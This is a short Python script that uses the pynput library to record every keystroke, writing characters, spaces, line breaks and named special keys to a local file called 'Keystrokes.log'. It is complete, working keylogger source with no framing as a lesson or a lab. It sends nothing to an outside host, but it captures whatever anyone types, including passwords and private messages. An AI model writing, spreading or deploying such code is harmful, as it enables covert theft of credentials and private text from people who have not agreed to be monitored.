from pynput import keyboard

log_file = "Keystrokes.log"

alt = False

def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(f"{key.char}")
    except AttributeError:
        with open(log_file, "a") as f:
            if key == keyboard.Key.space:
                f.write(f" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            else:
                f.write(f' [{key.name}] ')
def on_release(key):
    pass

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()